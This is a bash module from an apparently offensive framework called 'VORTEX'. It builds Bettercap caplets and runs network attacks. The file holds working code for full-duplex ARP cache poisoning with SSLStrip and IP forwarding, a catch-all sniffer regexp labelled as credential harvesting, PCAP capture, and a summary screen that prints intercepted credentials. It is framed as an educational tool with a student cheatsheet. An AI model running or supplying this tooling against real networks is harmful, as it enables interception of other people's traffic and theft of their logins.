#!/bin/bash
# =============================================================================
#  VORTEX FRAMEWORK — Module 4: Bettercap & Traffic Analysis Driver
#  Stage 4: Dynamic caplet factory, Wireshark-fidelity traffic dissection,
#           interactive session supervisor, and credential extraction.
# =============================================================================

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
STREAM_SCRIPT="${SCRIPT_DIR}/modules/wireshark_stream.py"

# -----------------------------------------------------------------------------
# _write_caplet_base <caplet_file> <log_dir>
# Writes clean passive network probe and sniffer directives into the caplet.
# NOTE: net.sniff.verbose is set to FALSE to eliminate the classic Bettercap
# packet flood spam that corrupts the terminal and prompt.
# -----------------------------------------------------------------------------
_write_caplet_base() {
    local caplet_file="$1"
    local log_dir="$2"

    cat > "$caplet_file" <<EOF
# -----------------------------------------------------------------------------
#  Vortex Runtime Caplet — generated $(date '+%Y-%m-%d %H:%M:%S')
#  Tuned for clean, readable output without the chaotic raw packet flood.
# -----------------------------------------------------------------------------

# Silence noisy background probe events from breaking the terminal
events.ignore net.probe
events.ignore endpoint.lost
events.ignore endpoint.new

# Host discovery: actively scans subnet for hosts
net.probe on

EOF

    # Packet capture output (Clean PCAP logging)
    if [ "${ENABLE_PCAP_DUMP:-true}" = "true" ]; then
        cat >> "$caplet_file" <<EOF
# Packet capture to standard PCAP file
set net.sniff.output ${log_dir}/vortex_capture.pcap

# CRITICAL: Disable verbose packet spew to eliminate the "sniff mess"
set net.sniff.verbose false

# Enable sniffer engine
net.sniff on

EOF
    fi

    # Credential logging directives
    if [ "${ENABLE_CREDENTIAL_LOG:-true}" = "true" ]; then
        cat >> "$caplet_file" <<EOF
# Credential harvesting regex (captures HTTP Basic, FTP, SMTP, plaintext tokens)
set net.sniff.regexp .*
EOF
    fi
}

# -----------------------------------------------------------------------------
# _write_caplet_aggressive <caplet_file>
# Appends full-duplex ARP spoofing and HTTP proxy directives to caplet.
# -----------------------------------------------------------------------------
_write_caplet_aggressive() {
    local caplet_file="$1"
    local fullduplex="${ARP_FULLDUPLEX:-true}"

    cat >> "$caplet_file" <<EOF

# ---- Full-Duplex MITM Profile ----
# Poisons ARP cache between targets and gateway to route traffic through this host
set arp.spoof.fullduplex ${fullduplex}
set arp.spoof.internal true
arp.spoof on

# HTTP proxy for SSLStrip and plaintext inspection
set http.proxy.sslstrip true
http.proxy on
EOF
}

# -----------------------------------------------------------------------------
# build_caplet <strategy> <log_dir>
# Factory function: compiles the appropriate caplet based on strategy.
# -----------------------------------------------------------------------------
build_caplet() {
    local strategy="$1"
    local log_dir="$2"
    local caplet_file="${CAPLET_PATH:-/tmp/vortex_runtime.cap}"

    if [ -z "$strategy" ] || [ -z "$log_dir" ]; then
        echo -e "\e[31m[-] build_caplet: Missing strategy or log_dir argument.\e[0m"
        return 1
    fi

    rm -f "$caplet_file"
    mkdir -p "$log_dir"

    echo -e "\e[34m[*] Compiling Bettercap runtime caplet: \e[36m$caplet_file\e[0m"

    _write_caplet_base "$caplet_file" "$log_dir"

    case "$strategy" in
        1|3)
            # Strategy 1 & 3: Clean Passive Sniffing
            ;;
        2)
            # Strategy 2: Aggressive MITM
            _write_caplet_aggressive "$caplet_file"
            ;;
        4)
            # Strategy 4: Clean Interactive REPL
            cat >> "$caplet_file" <<EOF

# Refresh host list on start
net.show
EOF
            ;;
        *)
            # Default to base
            ;;
    esac

    if [ ! -f "$caplet_file" ]; then
        echo -e "\e[31m[-] Caplet creation failed at: $caplet_file\e[0m"
        return 1
    fi

    echo -e "\e[32m[+] Caplet configured successfully (verbose packet spam disabled).\e[0m"
    return 0
}

# -----------------------------------------------------------------------------
# print_interactive_cheatsheet
# Displays an educational, teacher & student command guide before the REPL.
# -----------------------------------------------------------------------------
print_interactive_cheatsheet() {
    echo -e "\e[35m"
    echo "  ╔══════════════════════════════════════════════════════════════════════╗"
    echo "  ║         🎓 BETTERCAP INTERACTIVE COMMAND CHEATSHEET 🎓                ║"
    echo "  ╚══════════════════════════════════════════════════════════════════════╝"
    echo -e "\e[0m"
    echo -e "  \e[36mnet.show\e[0m             — View all active network hosts, IPs, and MAC vendors"
    echo -e "  \e[36mnet.probe on / off\e[0m   — Toggle active subnet host discovery"
    echo -e "  \e[36marp.spoof on / off\e[0m   — Toggle ARP cache poisoning MITM attack"
    echo -e "  \e[36mhttp.proxy on / off\e[0m  — Toggle HTTP proxy and SSLStrip inspection"
    echo -e "  \e[36mevents.show [N]\e[0m      — Print the last N discovered security/credential events"
    echo -e "  \e[36mticker on / off\e[0m      — Toggle real-time auto-refresh dashboard"
    echo -e "  \e[36mhelp [module]\e[0m        — Display interactive documentation for any command"
    echo -e "  \e[33mexit / quit\e[0m          — Restore ARP tables and return cleanly to Vortex"
    echo ""
    echo -e "  \e[32m[+] Tip: Verbose raw packet flood has been silenced for maximum clarity.\e[0m"
    echo -e "  \e[32m[+] All packets are still continuously written to vortex_capture.pcap.\e[0m"
    echo ""
}

# -----------------------------------------------------------------------------
# display_strategy_menu
# Prints the enhanced post-exploitation and traffic analysis menu.
# -----------------------------------------------------------------------------
display_strategy_menu() {
    echo -e "\n\e[35m  ╔══════════════════════════════════════════════════════════════════════╗\e[0m"
    echo -e "\e[35m  ║          STAGE 4: POST-EXPLOITATION & TRAFFIC ANALYSIS               ║\e[0m"
    echo -e "\e[35m  ╚══════════════════════════════════════════════════════════════════════╝\e[0m"
    echo -e "  \e[36m[1]\e[0m \e[1mWireshark Live Traffic Inspector\e[0m  — Clean, colorized real-time packet stream (No spam)"
    echo -e "  \e[36m[2]\e[0m \e[1mFull MITM Operation & Harvester\e[0m   — ARP Spoof + SSLStrip + Live Intercept Stream"
    echo -e "  \e[36m[3]\e[0m \e[1mPassive Network Dissector\e[0m         — Background host discovery + Wireshark Stream"
    echo -e "  \e[36m[4]\e[0m \e[1mBettercap Interactive Console\e[0m     — Clean REPL with student cheatsheet (Spam filtered)"
    echo -e "  \e[36m[5]\e[0m \e[1mLaunch Wireshark GUI\e[0m              — Desktop Graphical Packet Analyzer"
    echo ""
}

# -----------------------------------------------------------------------------
# display_data_summary <log_dir>
# Displays a comprehensive, clean summary of all extracted data.
# -----------------------------------------------------------------------------
display_data_summary() {
    local log_dir="$1"
    local pcap_file="${log_dir}/vortex_capture.pcap"
    local creds_file="${log_dir}/captured_credentials.txt"

    echo -e "\n\e[35m  ╔══════════════════════════════════════════════════════════════════════╗\e[0m"
    echo -e "\e[35m  ║                SESSION DATA & EXTRACTION SUMMARY                     ║\e[0m"
    echo -e "\e[35m  ╚══════════════════════════════════════════════════════════════════════╝\e[0m"

    # PCAP Details
    if [ -f "$pcap_file" ]; then
        local pcap_size
        pcap_size=$(du -h "$pcap_file" | cut -f1)
        local pkt_count="0"
        if command -v tshark &>/dev/null; then
            pkt_count=$(tshark -r "$pcap_file" 2>/dev/null | wc -l)
        fi
        echo -e "  \e[32m[+] Packet Capture File :\e[0m \e[36m$pcap_file\e[0m (\e[33m$pcap_size\e[0m, \e[33m$pkt_count packets\e[0m)"
    else
        echo -e "  \e[33m[!] PCAP File           :\e[0m None recorded in this session"
    fi

    # Credentials Details
    if [ -f "$creds_file" ] && [ -s "$creds_file" ]; then
        local num_creds
        num_creds=$(wc -l < "$creds_file")
        echo -e "  \e[31m[!] Captured Credentials:\e[0m \e[32m$num_creds found in $creds_file\e[0m"
        echo -e "\e[33m"
        cat "$creds_file" | head -n 10
        echo -e "\e[0m"
    else
        echo -e "  \e[36m[*] Plaintext Credentials:\e[0m None intercepted in this session"
    fi

    # Subnet Discovered Endpoints
    echo -e "  \e[34m[*] Active Subnet Endpoints Discovered:\e[0m"
    ip neigh show 2>/dev/null | awk '$4=="REACHABLE" || $4=="STALE" || $4=="DELAY" {printf "      • %-16s [%s] dev %s\n", $1, $5, $3}' | head -n 10
    echo -e "\e[35m  ╚══════════════════════════════════════════════════════════════════════╝\e[0m\n"
}

# -----------------------------------------------------------------------------
# _launch_wireshark_stream <iface> <log_dir> [pcap_out]
# Shared helper to launch wireshark_stream.py or fallback to tshark.
# -----------------------------------------------------------------------------
_launch_wireshark_stream() {
    local iface="$1"
    local log_dir="$2"
    local pcap_out="${3:-}"

    if [ "${ENABLE_WIRESHARK_STREAM:-true}" = "true" ] && [ -f "$STREAM_SCRIPT" ]; then
        local args=(-i "$iface" -l "$log_dir")
        [ -n "$pcap_out" ] && args+=(-w "$pcap_out")
        python3 "$STREAM_SCRIPT" "${args[@]}"
    elif command -v tshark &>/dev/null; then
        echo -e "\e[33m[*] Fallback: Direct TShark Stream\e[0m"
        if [ -n "$pcap_out" ]; then
            tshark -i "$iface" -l -w "$pcap_out"
        else
            tshark -i "$iface" -l
        fi
    else
        echo -e "\e[31m[-] Neither wireshark_stream.py nor tshark is available.\e[0m"
        return 1
    fi
}

# -----------------------------------------------------------------------------
# deploy_bettercap_phase <iface> <strategy> <log_dir>
# Orchestrates Bettercap and the Wireshark-Style Live Dissector.
# -----------------------------------------------------------------------------
deploy_bettercap_phase() {
    local iface="$1"
    local strategy="$2"
    local log_dir="$3"
    local caplet_file="${CAPLET_PATH:-/tmp/vortex_runtime.cap}"

    if [ -z "$iface" ] || [ -z "$strategy" ] || [ -z "$log_dir" ]; then
        echo -e "\e[31m[-] deploy_bettercap_phase: Missing required arguments.\e[0m"
        return 1
    fi

    mkdir -p "$log_dir"
    local pcap_out=""
    [ "${ENABLE_PCAP_DUMP:-true}" = "true" ] && pcap_out="${log_dir}/vortex_capture.pcap"

    case "$strategy" in
        1)
            # Profile 1: Wireshark Live Traffic Inspector (Terminal)
            echo -e "\e[34m[*] Launching Wireshark-Style Live Terminal Traffic Stream on \e[36m$iface\e[0m...\e[0m"
            _launch_wireshark_stream "$iface" "$log_dir" "$pcap_out"
            ;;

        2)
            # Profile 2: Full MITM Operation & Harvester (Bettercap background + Stream foreground)
            build_caplet "2" "$log_dir" || return 1

            echo -e "\n\e[31m[!] WARNING: Initiating Full-Duplex ARP Poisoning & SSLStrip.\e[0m"
            ORIG_IP_FORWARD=$(cat /proc/sys/net/ipv4/ip_forward 2>/dev/null || echo "0")
            sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1 || true
            echo -e "\e[32m[+] IPv4 packet forwarding enabled (net.ipv4.ip_forward=1).\e[0m"
            echo -e "\e[34m[*] Spawning Bettercap MITM supervisor in background...\e[0m"

            bettercap -iface "$iface" -caplet "$caplet_file" -silent &
            local bc_pid=$!
            BC_BG_PID="$bc_pid"
            sleep 2

            if ! kill -0 "$bc_pid" 2>/dev/null; then
                BC_BG_PID=""
                sysctl -w "net.ipv4.ip_forward=${ORIG_IP_FORWARD}" >/dev/null 2>&1 || true
                ORIG_IP_FORWARD=""
                echo -e "\e[31m[-] Bettercap failed to start in background. Check permissions or caplet.\e[0m"
                return 1
            fi

            echo -e "\e[32m[+] Bettercap MITM engine running (PID: $bc_pid).\e[0m"
            echo -e "\e[34m[*] Launching real-time intercepted traffic inspector...\e[0m"
            echo -e "\e[33m[*] Press 'q' or Ctrl+C at any time to halt MITM and restore ARP caches.\e[0m\n"
            sleep 1

            _launch_wireshark_stream "$iface" "$log_dir"

            # Clean shutdown of Bettercap to restore ARP cache
            echo -e "\n\e[33m[*] Halting Bettercap and un-poisoning ARP tables...\e[0m"
            kill -INT "$bc_pid" 2>/dev/null || kill -TERM "$bc_pid" 2>/dev/null
            wait "$bc_pid" 2>/dev/null
            BC_BG_PID=""
            sysctl -w "net.ipv4.ip_forward=${ORIG_IP_FORWARD}" >/dev/null 2>&1 || true
            ORIG_IP_FORWARD=""
            echo -e "\e[32m[+] Network state restored cleanly.\e[0m"
            ;;

        3)
            # Profile 3: Passive Network Dissector (Bettercap probe + Wireshark Stream)
            build_caplet "3" "$log_dir" || return 1

            echo -e "\e[34m[*] Launching background subnet probe and silent PCAP recorder...\e[0m"
            bettercap -iface "$iface" -caplet "$caplet_file" -silent &
            local bc_pid=$!
            BC_BG_PID="$bc_pid"
            sleep 2

            echo -e "\e[32m[+] Bettercap discovery engine active (PID: $bc_pid).\e[0m"
            echo -e "\e[34m[*] Starting live Wireshark packet view...\e[0m"
            sleep 1

            _launch_wireshark_stream "$iface" "$log_dir"

            kill -INT "$bc_pid" 2>/dev/null || kill -TERM "$bc_pid" 2>/dev/null
            wait "$bc_pid" 2>/dev/null
            BC_BG_PID=""
            ;;

        4)
            # Profile 4: Bettercap Interactive Suite (Clean REPL)
            build_caplet "4" "$log_dir" || return 1

            print_interactive_cheatsheet
            echo -e "\e[32m[+] Starting Bettercap interactive session...\e[0m"
            echo -e "\e[33m[!] Type 'exit' or press Ctrl+C to return to Vortex.\e[0m\n"

            bettercap -iface "$iface" -caplet "$caplet_file"
            local bc_exit=$?
            echo -e "\e[32m[+] Bettercap session completed (code: $bc_exit).\e[0m"
            ;;

        5)
            # Profile 5: Launch Wireshark GUI
            if [ "${ENABLE_WIRESHARK_GUI:-true}" != "true" ] || { [ -z "${DISPLAY:-}" ] && [ -z "${WAYLAND_DISPLAY:-}" ]; }; then
                echo -e "\e[33m[!] Graphical Wireshark GUI disabled or no display environment found.\e[0m"
                echo -e "\e[33m[*] Launching Terminal Wireshark Stream instead...\e[0m\n"
                _launch_wireshark_stream "$iface" "$log_dir" "$pcap_out"
            else
                echo -e "\e[32m[+] Launching Wireshark GUI on interface $iface...\e[0m"
                if command -v wireshark &>/dev/null; then
                    wireshark -k -i "$iface" &
                    echo -e "\e[32m[+] Wireshark GUI is active in window.\e[0m"
                    read -rp "  [Press Enter when done with Wireshark to continue]" _
                else
                    echo -e "\e[31m[-] Wireshark GUI not installed. Run: sudo apt install wireshark\e[0m"
                fi
            fi
            ;;

        *)
            echo -e "\e[33m[!] Invalid option '$strategy'. Defaulting to Wireshark Live Traffic Inspector.\e[0m"
            _launch_wireshark_stream "$iface" "$log_dir" "$pcap_out"
            ;;
    esac

    # Display final extraction summary
    display_data_summary "$log_dir"
    return 0
}
